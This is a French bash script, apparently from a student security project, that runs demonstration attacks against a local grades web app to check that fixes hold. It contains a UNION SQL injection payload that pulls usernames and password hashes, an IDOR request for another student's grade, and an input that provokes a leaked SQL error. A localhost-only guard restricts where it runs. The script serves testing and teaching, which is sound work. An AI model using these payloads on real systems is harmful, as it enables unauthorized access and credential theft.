#!/usr/bin/env bash
# Attaques de démonstration — UNIQUEMENT contre l'instance de test du groupe (localhost).
# Usage : ./scripts/attack_demo.sh [URL]   (défaut http://localhost:8080 sous kind, 8000 sous Compose)
# Résultat attendu APRÈS correction : [2] -> []  |  [3] -> {"error":"introuvable"} (404)
#                                     [4] -> [] ou {"error":"Une erreur interne est survenue"}, sans détail SQL
set -euo pipefail
BASE="${1:-http://localhost:8080}"
case "$BASE" in
  http://localhost*|http://127.0.0.1*) ;;
  *) echo "Refusé : cible hors périmètre ($BASE). Seule l'instance locale est autorisée."; exit 1 ;;
esac
JAR="$(mktemp)"; trap 'rm -f "$JAR"' EXIT
PW="${SEED_PASSWORD:-Passw0rd!demo}"

echo "[1] Connexion en tant qu'étudiant fictif alice"
curl -s -c "$JAR" -H 'Content-Type: application/json' \
  -d "{\"username\":\"alice\",\"password\":\"$PW\"}" "$BASE/login"; echo

echo "[2] V1 - Injection SQL via /api/search (UNION sur la table users)"
curl -s -b "$JAR" -G "$BASE/api/search" \
  --data-urlencode "q=zzz' UNION SELECT username, password_hash FROM users --"; echo

echo "[3] V2 - IDOR : lecture de la note d'un autre étudiant (id 4)"
curl -s -b "$JAR" "$BASE/api/grades/4"; echo

echo "[4] V5 - Erreur SQL divulguée"
curl -s -b "$JAR" -G "$BASE/api/search" --data-urlencode "q='"; echo

echo "Terminé. Vérifier l'événement : sqli_suspected dans les journaux (voir docs/INCIDENT_RESPONSE.md)."
